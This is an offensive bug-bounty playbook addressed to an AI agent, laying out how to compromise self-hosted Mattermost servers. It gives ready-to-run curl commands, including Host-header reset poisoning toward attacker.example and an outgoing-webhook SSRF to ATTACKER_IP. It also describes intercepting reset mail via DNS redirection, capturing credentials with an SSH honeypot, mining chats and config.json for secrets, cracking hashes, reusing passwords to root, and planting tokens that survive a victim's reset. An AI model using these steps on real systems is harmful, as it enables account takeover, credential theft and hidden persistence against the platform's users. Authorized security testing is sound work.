---
technology: "Mattermost"
kind: bug-bounty-methodology
audience: ai-agent
family: web-platforms
version: "1.1"
status: thin
source: "field-grounded methodology (Pass 2 new-unit wave B, 2026-11-12); enrichment pass 2026-12-03 adds API-authorization testing, SSRF surfaces, verified CVE table, and coverage closeout from primary sources"
provenance: "field-grounded (real deployments: ticket-system temp email → team invite → channel password leaks + config.json SqlSettings DSN → Users-table hash crack → password reuse to root; DNS-redirection interception of the password-reset mail with the token read off a tunnel capture → account reset → custom admin-login plugin steered to an SSH honeypot; adjacent-app hash crack reused into the chat, SSH credentials found in direct messages) + upstream-verified (mattermost api/v4 introduction.yaml for token/MMAUTHTOKEN/bearer/personal-access-token semantics and websocket auth; api/v4/users/password/reset + /reset/send endpoint records incl. no-permissions and non-SSO notes; docs.mattermost.com incoming/outgoing webhook pages incl. /hooks/<id> secret-bearer semantics and EnableIncomingWebhooks/EnableOutgoingWebhooks config keys). Thin unit — token and webhook semantics are upstream-verified, chains are field-shown. Companion overview: [[mattermost|Mattermost]]. Pass 2 new-unit wave B, 2026-11-12. Enrichment 2026-12-03 (verified against primary sources): GitHub Advisory Database / GHSA records and NVD for the 2025–2026 missing-authorization cluster (CVE-2025-58075/58073 invite-token join bypass, CVE-2025-41410 Slack-import email-ownership bypass, CVE-2025-10545 guest channel-member add, CVE-2025-14350/41443 guest enumeration, CVE-2026-6343 Playbooks public/private bypass) and SSRF/DoS cluster (CVE-2026-96259 OAuth-endpoint SSRF, CVE-2026-4339 Agents-plugin MCP SSRF, CVE-2026-20719 external-SVG link-embed DoS, CVE-2026-26246 PSD memory-exhaustion DoS); developers.mattermost.com personal-access-token, outgoing-webhook, slash-command and interactive-dialog references; mattermost/mattermost PR #40403 (unauthenticated client-config trimming) and api-reference system.yaml for the /api/v4/config/client?format=old fingerprint."
last-refresh: "2026-12-03"
---

# Mattermost bug bounty methodology

Target model: self-hosted Mattermost (single Go binary, React webapp) on 8065 or
behind a reverse proxy, MySQL or PostgreSQL on the same host or adjacent, config
at `/opt/mattermost/config/config.json`. Authorization for testing assumed.

Scope discipline: Mattermost-product surface. The chat subdomain's siblings
(ticketing, support portals) matter only as registration fodder; generic web bugs
belong to their own units. Mattermost bundled inside a GitLab Omnibus box shares
the front door — see [[gitlab|GitLab]].

## The Mattermost security model in one page

Mattermost ships a large, uniform REST surface (`/api/v4`) plus a WebSocket feed,
and every object in it — team, channel, post, file, playbook, user — is reachable
by ID. The framework handles authentication cleanly (session token, bearer, cookie,
all interchangeable), but **authorization is a per-endpoint, hand-written check**,
and that is exactly where the product repeatedly fails. The 2025–2026 advisory
record is dominated by CWE-862 (Missing Authorization) and CWE-863 (Incorrect
Authorization): guests enumerating teams and channels they should not see, members
reading private playbooks, invite tokens redirected to join arbitrary teams, Slack
import minting verified accounts in restricted domains. Read the pattern directly:

- **A valid session proves you are *a* user. It does not prove you may touch *this*
  object.** Object IDs are 26-char opaque strings, but opacity is not authorization —
  a two-account ID swap breaks handlers that forgot the ownership check (Phase 7).
- **Roles compose from system → team → channel scheme.** A guest, a channel member,
  and a team admin see different slices; the live bugs are endpoints that check the
  wrong scope, or none.
- **The archive is a credential store the platform faithfully indexes.** Access is
  the payload: passwords, DSNs, and SSH creds flow past channels and DMs (Phase 4).
- **config.json on disk is the master key.** Its `SqlSettings` DSN is a complete
  database credential; the file also holds webhook/OAuth/SMTP secrets (Phase 6).
- **The mail path is the account-takeover path.** Reset tokens live in email; any
  position that reads mail converts to an account (Phase 3).

### Where the money is (triage priority)

| Priority | Class | Typical Mattermost shape | Typical severity |
|---|---|---|---|
| 1 | Missing object-level authz (BOLA) | `/api/v4/{teams,channels,posts,files}/{id}` returns another tenant's object to a low-priv token | High–Critical |
| 2 | Missing function-level authz (BFLA) | Guest/member reaches admin or cross-scope endpoints (`/api/v4/channels`, playbooks `/get`, `/api/v4/teams`) | High |
| 3 | Access-chain into an account | Temp-email registration, invite-token/RelayState join bypass, reset-mail interception | High–Critical (full foothold) |
| 4 | Credential mining of the archive | Channel/DM search surfaces passwords, DSNs, SSH creds, webhook URLs | Critical (lateral + host) |
| 5 | config.json → database → hash crack → reuse | Host read of `SqlSettings` DSN, `Users` table, password reuse to root | Critical |
| 6 | Webhook abuse | `/hooks/<id>` incoming post-anywhere; outgoing/slash-command outbound = SSRF | Medium–High |
| 7 | SSRF via server-side fetchers | OAuth userinfo/token endpoints, link-embed unfurl, Agents-plugin attachments | Medium–High |
| 8 | Personal access tokens as persistence | Non-expiring bearer loot on any compromised account | (amplifier) |
| 9 | User/account enumeration | Login/registration/reset error-shape oracle; guest team/channel listing | Low–Medium |
| 10 | Upload/parse DoS | Crafted PSD/SVG/image memory exhaustion or client crash | Low–Medium |

Phases 0–1 build your map and your first account; Phases 2–4 and 7 are where most
payouts come from; Phases 5–6 and 8 round out coverage and the host pivot. Work
them in order on a fresh target.

## Phase 0 — Fingerprint and surface map

Goal: confirm Mattermost, read the version and registration posture without
authenticating, and capture the baseline error shapes you will diff against.

```bash
# vhost enum first: the chat lives on its own hostname
ffuf -w subdomains.txt -u http://198.51.100.10 -H "Host: FUZZ.example.com"
curl -s http://chat.example.com/api/v4/users/me   # 401 JSON = API live
curl -s http://chat.example.com/api/v4/users/login \
  -H 'Content-Type: application/json' -d '{}'      # shape of the auth error
```

Expected outputs (record verbatim — these are your diff baseline):

```bash
# unauthenticated /users/me
# -> 401 {"id":"api.context.session_expired.app_error","message":"Invalid or expired session...","status_code":401}

# the unauthenticated version/posture oracle — works pre-login, no token:
curl -s 'http://chat.example.com/api/v4/config/client?format=old'
# -> {"Version":"11.4.0","BuildNumber":"...","EnableSignUpWithEmail":"true",
#     "EnableOpenServer":"false","EnableLdap":"false","EnableSaml":"true", ...}
```

- `GET /api/v4/config/client?format=old` is **unauthenticated** and returns
  `Version` plus the login/SSO posture (upstream-verified; the logged-out response
  was trimmed in 2025 but still carries `Version`, login, and SSO settings). On
  servers before v11 the call returns `501` without `?format=old`. This one request
  hands you the version for the CVE table (Phase 9) and tells you which auth methods
  are live — read `EnableSignUpWithEmail`, `EnableOpenServer`, `EnableSaml`,
  `EnableLdap` before probing registration or the reset flow.
- Product markers: "Mattermost" branding on the login page, ` Collaborate with
  your team in real-time` marketing line, `/api/v4/` paths. `GET /api/v4/system/ping`
  returns `{"status":"OK"}` on a live server.
- Check registration posture immediately: open signup, invite-only, email-domain
  restriction. The error messages differ for existing vs unknown users — that is
  the username oracle (field-proven). Capture both responses; a status/body/wording
  delta is the enumeration finding.
- Note any SSO/LDAP button (and the `EnableSaml`/`EnableLdap` flags above):
  reset-flow takeover (Phase 3) does not apply to SSO accounts (upstream: non-SSO
  users only). SSO/SAML *does* open the invite-token/RelayState join bypass surface
  (Phase 1, CVE-2025-58075/58073) — note the version.

**Evidence to capture:** the `config/client` JSON (version + posture), the 401/422
baselines, the registration error pair. These drive every later decision.

## Phase 1 — Getting the first account (access chains)

Ordered by cost, cheapest first:

1. **Password reuse from any adjacent foothold** (field chain): crack or steal
   credentials from another app on the target (an export function, a hash dump)
   and replay them against the chat login. Internal tools share passwords with
   the chat more often than with anything else.
2. **Temporary corporate address** (field chain): if a support/ticketing portal
   issues a company email to unauthenticated visitors (ticket threads by mail),
   use that address to satisfy domain-restricted signup or a team invite. The
   invite-confirmation link lands in the same ticket thread you already read.
3. **Invite-token / join-flow authorization bypass** (current-year technique):
   Mattermost's invite and SSO join flows have repeatedly failed to verify that
   the joining user is entitled to the team they land in. On unpatched servers a
   *valid invite token for one team* can be steered to join a different,
   restricted team by manipulating the SAML `RelayState` (CVE-2025-58075) or the
   OAuth `state` (CVE-2025-58073) carried through the login redirect. The Slack
   import path is a sibling: it minted verified accounts with arbitrary email
   domains, bypassing email-domain team restrictions (CVE-2025-41410). Check the
   server version from Phase 0 against Phase 9 before assuming the gate holds.
4. **Password-reset interception** (Phase 3) when you control any part of the
   mail path.
5. **Webhook/token leak from integrations** (Phase 5) — no login needed at all.

**Decision point:** registration open or domain-satisfiable → register two
accounts now (you need the pair for Phase 7). Registration closed but SSO/SAML
present and version in the CVE-2025-58075 range → the join-flow bypass is the
cheapest path. Neither → mail path (Phase 3) or adjacent-foothold reuse.

**Evidence to capture:** the exact request that produced an account (registration
body or the manipulated invite/redirect), the resulting login, and the token.
State-changing: creating an account is a write — do it once per identity you need,
not at volume, and clean the accounts up when the engagement closes.

## Phase 2 — Session and token handling

Verified semantics (upstream API introduction):

```bash
# login → session token in the Token response header
curl -si -X POST http://chat.example.com/api/v4/users/login \
  -H 'Content-Type: application/json' \
  -d '{"login_id":"user@example.com","password":"Password123!"}'
# Token: hyr5dmb1mbb49c44qmx4whniso

# two interchangeable uses of the same token:
curl -s -H 'Authorization: Bearer hyr5dmb1mbb49c44qmx4whniso' \
  http://chat.example.com/api/v4/users/me
curl -s -H 'Cookie: MMAUTHTOKEN=hyr5dmb1mbb49c44qmx4whniso' \
  http://chat.example.com/api/v4/users/me
```

Expected: both return the authenticated `/users/me` object (your user id, roles,
email). The `roles` field (`system_user`, `system_guest`, `system_admin`, plus
team/channel scheme roles) is your privilege baseline — record it; Phase 7 is the
test of whether the server honors it.

- **Personal access tokens** (Account Settings → Security, or System Console)
  do not expire until revoked — the best persistence loot on a compromised
  account. Same `Authorization: Bearer` consumption as session tokens. They must
  be enabled server-wide (`EnableUserAccessTokens`) and the creating user needs
  the permission; by default only admins hold it. If you can mint one, it survives
  the victim's password reset and session purge (upstream-verified). Mint:

  ```bash
  curl -s -X POST http://chat.example.com/api/v4/users/me/tokens \
    -H 'Authorization: Bearer <session>' \
    -H 'Content-Type: application/json' \
    -d '{"description":"ci"}'
  # -> {"id":"...","token":"<pat>","user_id":"...","description":"ci"}
  ```

- The WebSocket endpoint `/api/v4/websocket` authenticates with the same cookie
  or header — real-time event streams without polling.
- Pagination: `per_page` defaults to 60, max 200 — set it explicitly when
  enumerating users, teams, or channels.
- Rate limiting is visible in `X-Ratelimit-Limit`/`X-Ratelimit-Remaining`
  response headers; back off before lockouts on password guessing.
- With any shell on the host: sessions are rows in the database — clearing or
  minting them there is quieter than password changes.

**Evidence to capture:** the `Token` header, the `/users/me` roles object, and —
if you mint a PAT — the token id so you can revoke it in the cleanup step.

## Phase 3 — Password-reset interception chain

The reset flow (upstream-verified shape, field-proven end to end):

1. `POST /api/v4/users/password/reset/send` with `{"login_id":"victim@example.com"}`
   — **no permissions required**. The server emails a link containing a
   one-use, time-limited token (field shape:
   `/reset_password_complete?token=<token>`, link advertised as expiring in a
   day).
2. `POST /api/v4/users/password/reset` with `{"token":"<token>","new_password":"…"}`.

```bash
# step 1 — trigger (returns 200 regardless of whether the account exists)
curl -si -X POST http://chat.example.com/api/v4/users/password/reset/send \
  -H 'Content-Type: application/json' -d '{"email":"victim@example.com"}'
# -> HTTP/1.1 200 OK   {"status":"OK"}
```

Note the oracle discipline: `/reset/send` intentionally returns `200` for unknown
addresses too, so it is *not* a clean enumeration oracle on a patched server —
rely on the registration/login delta from Phase 0 instead.

Interception positions, cheapest first:

- **You control DNS for the mail hostname** (field chain: a leaked key let the
  operator re-point the mail subdomain at their box). Trigger a reset, capture
  SMTP on your tunnel interface — `wireshark`, display filter
  `tcp.port == 25` — and read the token straight out of the message body.
- **You are on the mail path**: mailbox access anywhere (see [[pop3|pop3]] /
   [[smtp|smtp]] sibling units for the mail-credential side) or a relay
  position on the target's MX.
- **Reset tokens are one-use**: race the victim only if you can read their mail
  continuously; otherwise pick dormant accounts.

**Host-header angle:** if the deployment builds the reset link from the inbound
`Host`/`X-Forwarded-Host` rather than `ServiceSettings.SiteURL`, a poisoned header
on the `/reset/send` request can rewrite the link host to a box you control — the
token then walks to you when the victim clicks. Probe once and compare the email:

```bash
curl -si -X POST http://chat.example.com/api/v4/users/password/reset/send \
  -H 'Host: attacker.example' -H 'Content-Type: application/json' \
  -d '{"email":"victim@example.com"}'
# finding = the delivered link uses attacker.example instead of SiteURL
```

After takeover, walk the account: profile (email → username map), teams,
channels, direct messages, and Account Settings for personal access tokens.

**Evidence to capture:** the triggered-reset timestamp, the captured token (redact
in the report), and a single confirming `/users/me` call as the reset account —
never the whole mailbox or channel history.

## Phase 4 — Team and channel recon as a credential source

The archive is the payload (field chains, both directions):

- Read `town-square` and default team channels first — onboarding chatter,
  "the password format is …" hints, and outright credentials show up here.
- Direct messages beat channels for secrets: one field deployment had SSH
  credentials waiting in a DM conversation; another leaked a password variant
  in-channel that later cracked the database administrator's hash.
- Use the in-app search aggressively (passwords, "login", hostnames, "key");
  the server indexes message history. Via API:

  ```bash
  # search your accessible posts for secrets — one targeted query, not a scrape
  curl -s -X POST http://chat.example.com/api/v4/teams/<team_id>/posts/search \
    -H 'Authorization: Bearer <token>' -H 'Content-Type: application/json' \
    -d '{"terms":"password","is_or_search":true}'
  # also: "ssh", "BEGIN RSA", "api_key", "token", internal hostnames
  ```

- Watch for **custom plugins** in the UI (field chain): a bespoke
  "admin logs into remote servers" plugin is a credential-interception
  opportunity — steer the flow at a host you control (an SSH honeypot answers
  with usable credentials) or read its stored targets.

**Scope discipline:** search returns posts you can already see; that is in bounds.
Do *not* pull entire channel histories or every DM thread into evidence — capture
only the specific message that proves the credential leak, with surrounding context
redacted. Mining is read-only; it does not change state, but it does read private
data, so keep the pull minimal and the retention short.

**Evidence to capture:** the single post/DM proving the leak (ids + redacted body),
and the exact search term that surfaced it, so a triager can reproduce without you
exporting the archive.

## Phase 5 — Webhook abuse and server-side request forgery

Verified model (upstream docs):

```bash
# incoming webhook: secret URL, Slack-compatible JSON body
curl -s -X POST http://chat.example.com/hooks/xxx-generatedkey-xxx \
  -H 'Content-Type: application/json' \
  -d '{"channel":"town-square","text":" maintenance window 02:00"}'
```

- **Finding them**: webhook URLs appear in CI configs, monitoring setups,
  scripts, and shell history on any host you reach — grep for `/hooks/`.
- **Value**: posting into any channel the creator could see, including private
  channels — phish the team from inside its own tool. Default posting username
  is `webhook` unless username overrides are enabled (config keys
  `EnableIncomingWebhooks`, `EnableOutgoingWebhooks`, override settings).
- **Outgoing webhooks** are the inverse: trigger words in public channels make
  the *server* POST to integrator-chosen URLs — a ready-made SSRF/beacon
  primitive and a place to harvest internal URLs from config once on disk.
- With an account: Integrations menu lists what exists; create your own to
  keep a foothold that survives password resets.

### SSRF surfaces (the server as your HTTP client)

Several integration features make the Mattermost server issue outbound requests to
URLs an authorized user supplies. Each is an SSRF primitive — gate it on your
program's rules and prove it with a single callback, never an internal port scan.

- **Outgoing webhooks / slash commands.** A slash command or outgoing webhook is
  configured with a callback URL; when triggered, the *server* POSTs to it (with a
  verification token). Whoever can create one chooses the destination. The
  interactive-dialog opener `POST /api/v4/actions/dialogs/open` and the
  `OutgoingIntegrationRequestsTimeout` setting (default `30`s) are the same class.
  Point the URL at a canary you control and confirm the inbound hit:

  ```bash
  # create an outgoing webhook aimed at a collaborator you control, then trigger it
  curl -s -X POST http://chat.example.com/api/v4/hooks/outgoing \
    -H 'Authorization: Bearer <token>' -H 'Content-Type: application/json' \
    -d '{"team_id":"<team>","display_name":"x","trigger_words":["ssrfcanary"],
         "callback_urls":["http://ATTACKER_IP/cb"]}'
  # PoC = the server reaches ATTACKER_IP/cb (and, if blind, an in-scope 169.254.169.254 probe)
  ```

- **OAuth-connection endpoints (CVE-2026-96259).** On Mattermost ≤ 11.9.1 a System
  Administrator could set an outgoing-OAuth token/userinfo endpoint to an internal
  URL and the server returned the raw response body — a post-admin SSRF-with-read.
  Treat it as a pivot amplifier once you hold admin, not a pre-auth bug.
- **Agents/MCP plugin (CVE-2026-4339).** The Agents plugin's MCP server did not
  validate attachment URLs against private ranges (affected 10.11.x ≤ 10.11.18,
  11.5.x ≤ 11.5.6, 11.6.x ≤ 11.6.3) — internal-service exfiltration where the
  plugin is deployed.
- **Link-embed / unfurl rendering (CVE-2026-20719).** Rendering external SVGs on
  link embeds crashed the webapp/desktop clients — a content-injection DoS rather
  than a read primitive, but the same "server/client fetches a URL you chose" shape.

```go
// VULNERABLE — integrator-chosen URL fetched with no destination allowlist
func (p *Plugin) callOutgoing(rawURL string, body []byte) (*http.Response, error) {
    return http.Post(rawURL, "application/json", bytes.NewReader(body)) // SSRF
}

// SAFER — resolve, reject private/link-local/metadata, pin scheme, no redirects
func (p *Plugin) callOutgoing(rawURL string, body []byte) (*http.Response, error) {
    u, err := url.Parse(rawURL)
    if err != nil || u.Scheme != "https" {
        return nil, errBadURL
    }
    ips, _ := net.LookupIP(u.Hostname())
    for _, ip := range ips {
        if ip.IsLoopback() || ip.IsPrivate() || ip.IsLinkLocalUnicast() {
            return nil, errBlockedHost // 169.254.169.254, 127.0.0.0/8, 10/8, etc.
        }
    }
    client := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error {
        return http.ErrUseLastResponse // do not follow redirects into the private range
    }}
    return client.Post(u.String(), "application/json", bytes.NewReader(body))
}
```

**Evidence to capture:** the create-request, the trigger, and the inbound callback
log line (timestamp + source) — one hit proves it. For the read variants, the single
echoed internal response body (redacted), not a swept range.

## Phase 6 — Config and database loot (host foothold)

```bash
cat /opt/mattermost/config/config.json | grep -A6 SqlSettings
#   "SqlSettings": {
#     "DriverName": "mysql",
#     "DataSource": "mmuser:Passw0rd!@tcp(127.0.0.1:3306)/mattermost?...",
```

- The DSN is a complete database credential — replay it immediately
  (`mysql -u mmuser -p mattermost`).
- In the database: the `Users` table holds password hashes. Crack them against
  patterns learned in chat (field chain: an in-channel password variant cracked
  the privileged account, which then authenticated as root on the host via
  password reuse).
- Correlate config `ServiceSettings` with the running port; the local 8065
  listener is often reachable from a shell even when the proxy is hardened.

More secrets in the same file (grep once, triage all of it):

```bash
grep -E '"(DataSource|.*Secret|.*Password|AtRestEncryptKey|Salt)"' \
  /opt/mattermost/config/config.json
# SqlSettings.DataSource            -> DB login (above)
# FileSettings.AmazonS3SecretAccessKey -> object-store creds
# EmailSettings.SMTPPassword        -> the mail path (feeds Phase 3)
# ServiceSettings.SiteURL           -> canonical host (contrast with Host-header probe)
# *.AtRestEncryptKey / PasswordSettings salts -> hash-cracking parameters
```

- The `config.json` may instead live in the database (`FileSettings`/config-in-DB
  deployments) or be overridden by `MM_*` environment variables — check the process
  environment (`/proc/<pid>/environ`) when the file looks sparse.
- The Mattermost `Users.Password` hashes are bcrypt — seed hashcat (`-m 3200`) with
  the channel-mined patterns rather than a blind wordlist.

**Evidence to capture:** the DSN and one successful authenticated DB query proving
reach (e.g. `SELECT COUNT(*) FROM Users;`), not a dump of the `Users` table. A hash
you intend to crack is captured as the single row, offline.

## Phase 7 — API authorization testing (BOLA / BFLA against /api/v4)

Goal: the money phase on current Mattermost. The 2025–2026 record shows the recurring
bug is a missing or wrong authorization check on an `/api/v4` endpoint — guests and
members reaching objects and listings their role should not. Every object-by-id route
gets tested with two accounts of different privilege.

### 7.1 The two-account method

Register account **A** and account **B** (Phase 1) in different teams/channels, or
one member and one guest. Capture an object id as B, request it as A:

```bash
# B creates/owns a post; capture its id
PID=$(curl -s -X POST http://chat.example.com/api/v4/posts \
  -H "Authorization: Bearer $TOKEN_B" -H 'Content-Type: application/json' \
  -d '{"channel_id":"<B_channel>","message":"owned by B"}' | jq -r .id)

# A — who is not in B's channel — tries to read it
curl -s -o /dev/null -w '%{http_code}\n' \
  -H "Authorization: Bearer $TOKEN_A" http://chat.example.com/api/v4/posts/$PID
# secure: 403/404   finding: 200 + B's post body = BOLA
```

Systematize across the object families — same shape, different route:

```bash
for ep in \
  "channels/<B_channel>" \
  "channels/<B_channel>/posts" \
  "teams/<B_team>" \
  "teams/<B_team>/members/<B_user>" \
  "files/<B_file>/info" \
  "users/<B_user>" ; do
  code=$(curl -s -o /dev/null -w '%{http_code}' \
    -H "Authorization: Bearer $TOKEN_A" "http://chat.example.com/api/v4/$ep")
  echo "$code  $ep"
done
# any 200 on another tenant's object that returns a body is the finding
```

Where authorization hides — test all of them: path ids, the `in_channel`/`in_team`
query filters on search, bodies of *list* endpoints that leak ids you then pivot on
(a `/users` page leaking emails feeds `/users/{id}/tokens`-style follow-ups), and
the 403-vs-404 side channel (foreign objects 403 while your own non-existent ones
404 lets you enumerate existence inside your scope). Opaque 26-char ids slow
enumeration; they do not stop a two-account swap.

### 7.2 Function-level and role-scope gaps (BFLA)

Test privileged and cross-scope listings with a *regular* or *guest* token — this is
the exact shape of the current-year CVEs:

```bash
# guest token hitting broad listings that should be scope-restricted
curl -s -H "Authorization: Bearer $GUEST_TOKEN" \
  'http://chat.example.com/api/v4/channels?per_page=200'          # public-channel discovery (cf. CVE-2025-41443)
curl -s -H "Authorization: Bearer $GUEST_TOKEN" \
  'http://chat.example.com/api/v4/teams?per_page=200'             # team enumeration (cf. CVE-2025-14350)
curl -s -X POST -H "Authorization: Bearer $GUEST_TOKEN" \
  http://chat.example.com/api/v4/channels/<priv>/members \
  -d '{"user_id":"<victim>"}'                                     # add arbitrary member (cf. CVE-2025-10545)
```

A guest or member that enumerates teams/channels it was never added to, reads a
private playbook via the Playbooks `/get` route (CVE-2026-6343), or adds members to
a channel it does not administer, is a missing/incorrect-authorization finding. Map
each to the CWE-862/863 class and the program's rubric.

```go
// VULNERABLE — authenticated, but no scope/ownership check on the target object
func (a *App) GetChannelForUser(c *Context, channelID string) {
    ch, _ := a.Srv().Store.Channel().Get(channelID, true)
    c.Write(ch) // any logged-in caller reads any channel by id
}

// SECURE — permission checked against *this* channel before the read
func (a *App) GetChannelForUser(c *Context, channelID string) {
    if !a.HasPermissionToChannel(c.Session.UserId, channelID, model.PermissionReadChannel) {
        c.Err = model.NewAppError("GetChannel", "api.context.permissions.app_error",
            nil, "", http.StatusForbidden)
        return
    }
    ch, _ := a.Srv().Store.Channel().Get(channelID, true)
    c.Write(ch)
}
```

### 7.3 Coverage matrix

| Test | Request | Expected (secure) | Signal |
|---|---|---|---|
| No token on object route | plain request | 401 | 200 = missing authn |
| A's token, B's object | swap id | 403/404 | 200 + body = BOLA |
| Guest token, broad listing | `/channels`, `/teams` | only joined scope | foreign objects listed = BFLA |
| Guest adds channel member | POST members | 403 | 200 = CVE-2025-10545 class |
| Invite token, swapped team | manipulate RelayState/state | join blocked | joined restricted team = CVE-2025-58075 class |
| Private playbook via `/get` | member token | 403 | 200 = CVE-2026-6343 class |
| 403 vs 404 side channel | own-missing vs foreign | identical | divergence = existence oracle |

**Evidence to capture:** the paired requests (A-token/B-object), both status lines,
and the leaked body with another user's identifying fields highlighted and the rest
redacted. One object proves the class — do not enumerate the whole tenant.

## Phase 8 — Enumeration, persistence, and upload/parse DoS (lower tier)

- **User/account enumeration:** the registration/login error delta (Phase 0) and the
  guest listings (7.2) are the oracles. Report the delta, not a harvested user list.
- **Persistence:** a minted personal access token (Phase 2) and an attacker-created
  incoming/outgoing webhook both survive the victim's password reset. Note them as
  amplifiers on an account-takeover report and revoke them at cleanup.
- **Upload/parse DoS (single-request, authenticated):** crafted media has repeatedly
  exhausted server memory or crashed clients — a malformed PSD driving unbounded
  allocation (CVE-2026-26246) or an external SVG on a link embed (CVE-2026-20719).
  These are *authorized-engagement only*: one crafted upload, observe, stop. Never
  loop them — availability tests at volume are out of scope unless explicitly
  permitted and monitored.

## Noise and scope discipline (what NOT to do at volume)

- **No credential-stuffing or password-spray floods.** The login endpoint is
  rate-limited and lockout-prone; `X-Ratelimit-Remaining` is your budget. Prove
  weak-auth with a handful of requests, never a run.
- **No archive scraping.** Search returns what you can already see; pull the single
  message that proves a leak, not channel or DM history in bulk. You are reading
  private data — minimize and redact.
- **No internal port scanning via SSRF.** One in-scope canary/metadata probe is the
  PoC; sweeping the internal range from the server is noisy and usually out of scope.
- **No repeated DoS.** PSD/SVG/image-parser bugs are demonstrated with one request
  under explicit authorization, then stopped.
- **State changes are gated and reversible.** Account creation, webhook/PAT creation,
  posting, password resets on live accounts — do each once, log the id, and undo it
  in a cleanup pass. Prefer dormant/test accounts for reset races.
- **Enumeration is a report, not a dataset.** Capture the error-shape delta or the
  one over-scope listing response; do not exfiltrate the enumerated set.

## Phase 9 — Verified CVE quick table (weighted to current year)

Technique-defining advisories; gate every check on the version from Phase 0
(`/api/v4/config/client?format=old`) and audit the *deployed* build, not the repo.

| Area | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| Invite/join authz | CVE-2025-58075 (CWE-862, High) | Valid invite token + manipulated SAML `RelayState` joins a different, restricted team | 10.5.11 / 10.10.3 / 10.11.2 |
| Invite/join authz | CVE-2025-58073 (CWE-862, High) | Same bypass via the OAuth `state` parameter | 10.5.11 / 10.10.3 / 10.11.2 |
| Registration gate | CVE-2025-41410 (CWE-862, 5.4) | Slack import mints verified accounts with arbitrary email domains → bypass email-domain team restriction | 10.5.11 / 10.10.3 / 10.11.3 |
| Channel authz | CVE-2025-10545 (CWE-863) | Guest adds arbitrary members to their private channels | per advisory |
| Enumeration | CVE-2025-14350 (CWE-862) | Authenticated user enumerates teams + URL-names via channel-mention handling | per advisory |
| Channel discovery | CVE-2025-41443 (CWE-862, 5.x) | Guest discovers active public channels + metadata via a listing endpoint | 8.0.0-20250822… |
| Playbooks authz | CVE-2026-6343 (CWE-863, 4.3) | Member without permission reads public playbooks via Playbooks `/get` | 10.11.14 / 11.4.4 / 11.5.2 |
| OAuth SSRF (read) | CVE-2026-96259 (SSRF) | Admin points outgoing-OAuth token/userinfo endpoint at an internal URL; raw response returned | > 11.9.1 |
| Agents SSRF | CVE-2026-4339 (SSRF) | Agents/MCP plugin fetches attachment URLs without private-range checks | 10.11.19 / 11.5.7 / 11.6.4 |
| Link-embed DoS | CVE-2026-20719 (CWE-754, 4.3) | External SVG on a link embed crashes webapp/desktop clients | 10.11.12 / 11.2.4 / 11.3.2 / 11.4.1 |
| Upload DoS | CVE-2026-26246 (CWE-789, 4.3) | Crafted PSD upload → unbounded allocation → server memory exhaustion | 10.11.11 / 11.2.3 / 11.3.1 / 11.4.0 |

Older than ~1 year, context only: the product's long tail is the same two classes —
missing authorization on `/api/v4` objects and listings, and integration/webhook
secrets as bearer credentials. A pre-v10 target is almost certainly exposed to
*some* member/guest over-scope read; confirm the specific endpoint rather than
citing an archival CVE.

## Decision points

- Login possible → Phase 2/4/7 (tokens, archive, API authz) — Phase 7 is the
  highest-yield on a patched-looking target.
- Registration blocked, no creds → Phase 3 (reset interception), Phase 1.2
  (temp-email), or — if SSO/SAML and the version matches — the invite-token/
  RelayState bypass (Phase 1.3). Check the mail path and the version before brute
  force; rate limits bite.
- Two accounts in hand → Phase 7 first; the two-account swap is where current
  payouts concentrate.
- Host shell → Phase 6 first; config.json outranks everything else on the box.
- Chat present but unauthenticated surface empty → hunt webhook URLs and tokens
  on adjacent hosts (they bypass the login entirely) and read the version oracle
  for a CVE match.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and
could not break is evidence; a ticked checklist is not. Record method, payloads,
result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A low-priv/guest token reads another scope's object by id | every cross-object swap returns 401/403/404 with no body (7.1) |
| A guest enumerates teams/channels outside its membership | broad listings return only joined scope (7.2) |
| An invite token joins a team other than the one it was issued for | RelayState/OAuth-state manipulation is rejected (1.3) |
| Registration gate is bypassable | no signup/invite/Slack-import path yields an in-domain verified account (1) |
| The reset link host is attacker-controllable | the delivered link always uses `SiteURL`, not the inbound Host (3) |
| A server-side fetcher reaches internal targets | every integration URL is allowlisted / private ranges blocked (5) |
| Secrets cross a boundary I can read | sensitive traffic is TLS-protected on every segment observed; config secrets not reachable without the host |
| A single request denies service | upload/parse and resource limits hold under the one authorized probe (8) |

The claim you can rarely close from outside: plaintext-on-the-wire when TLS
terminates upstream of the Go binary (the 8065 listener often speaks plain HTTP).
Name it as a deployment requirement on the operator, not a property of the app.

## Tool mapping (in prose)

Burp Suite or ZAP for the registration/login oracle work, the two-account authz
swap (Autorize automates the passive version), and for steering plugin and
invite/SSO redirect flows; curl and jq for every `/api/v4` call above; Wireshark on
the tunnel interface for reset-mail interception; the mysql or psql client against
the DSN; hashcat (`-m 3200`, bcrypt) for the Users-table hashes, seeded with
patterns mined from channels; ffuf or a sibling enumerator for the chat vhost. An
SSH honeypot (e.g. a simple callback listener) for custom-plugin interception, and
any out-of-band collaborator (an HTTP canary you control) for the webhook/SSRF PoCs.

## References

- Mattermost API v4 reference (system.yaml — `/api/v4/config/client`, `/system/ping`) — https://github.com/mattermost/mattermost-api-reference/blob/master/v4/source/system.yaml
- Mattermost PR #40403, limiting unauthenticated client config (confirms `Version`/login/SSO remain in the logged-out response) — https://github.com/mattermost/mattermost/pull/40403
- Mattermost personal access tokens (enablement, non-expiry, bearer use) — https://developers.mattermost.com/integrate/reference/personal-access-token/
- Mattermost outgoing webhooks — https://docs.mattermost.com/integrations-guide/outgoing-webhooks
- Mattermost slash commands — https://docs.mattermost.com/integrations-guide/slash-commands.html
- Mattermost interactive dialogs (`/api/v4/actions/dialogs/open`) — https://developers.mattermost.com/integrate/plugins/interactive-dialogs/
- Mattermost integrations configuration (`OutgoingIntegrationRequestsTimeout`, webhook enable keys) — https://docs.mattermost.com/administration-guide/configure/integrations-configuration-settings
- CVE-2025-58075, invite-token / RelayState team-join authorization bypass — https://zeropath.com/blog/cve-2025-58075-mattermost-authorization-bypass
- CVE-2025-41410, Slack-import email-ownership bypass (GHSA-3q4q-wqm6-hvf3) — https://github.com/advisories/GHSA-3q4q-wqm6-hvf3
- CVE-2025-58073, invite-token / OAuth-state bypass — https://advisories.gitlab.com/golang/github.com/mattermost/mattermost/server/v8/CVE-2025-58073/
- CVE-2025-10545, guest adds arbitrary private-channel members — https://www.sentinelone.com/vulnerability-database/cve-2025-10545/
